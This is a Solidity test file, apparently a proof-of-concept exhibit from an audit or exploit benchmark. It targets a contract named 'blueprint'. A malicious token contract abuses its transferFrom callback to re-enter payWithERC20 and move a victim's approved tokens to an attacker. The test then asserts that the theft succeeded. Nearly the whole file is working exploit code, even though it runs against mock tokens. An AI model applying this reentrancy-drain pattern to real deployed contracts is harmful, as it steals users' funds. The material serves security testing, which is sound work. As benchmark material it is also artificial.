// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract CallbackToken_225_L15_r2 {
    address public immutable blueprint;
    address public immutable mockToken;
    address public immutable victim;
    address public immutable attacker;
    uint256 public immutable stealAmount;
    bool public triggered;

    constructor(address _blueprint, address _mockToken, address _victim, address _attacker, uint256 _stealAmount) {
        blueprint = _blueprint;
        mockToken = _mockToken;
        victim = _victim;
        attacker = _attacker;
        stealAmount = _stealAmount;
    }

    function transferFrom(address, address, uint256) external returns (bool) {
        if (!triggered) {
            triggered = true;
            (bool ok,) = blueprint.call(
                abi.encodeWithSignature(
                    "payWithERC20(address,uint256,address,address)",
                    mockToken,
                    stealAmount,
                    victim,
                    attacker
                )
            );
            require(ok, "callback failed");
        }
        return true;
    }
}

contract Exploit_225_L15_r2 is ExhibitHarness {
    function exploit() internal override {
        address victim = vm.addr(0xA11CE);
        address attacker = address(0xB0B);
        uint256 stealAmount = 1000 ether;

        mockToken.mint(victim, stealAmount);
        vm.prank(victim);
        mockToken.approve(address(blueprint), stealAmount);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        CallbackToken_225_L15_r2 malicious = new CallbackToken_225_L15_r2(
            address(blueprint), address(mockToken), victim, attacker, stealAmount
        );
        blueprint.addPaymentAddress(address(malicious));
        blueprint.setCreateAgentTokenCost(address(malicious), 1);

        string memory base64Proposal = "proposal";
        string memory serverURL = "server";
        (bytes memory sig,) = generateSignature(projectId, base64Proposal, serverURL);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            projectId, base64Proposal, attacker, serverURL, address(malicious), sig
        );

        assertEq(mockToken.balanceOf(victim), victimBefore - stealAmount, "victim did not lose tokens");
        assertEq(mockToken.balanceOf(attacker), attackerBefore + stealAmount, "attacker did not gain tokens");
    }
}
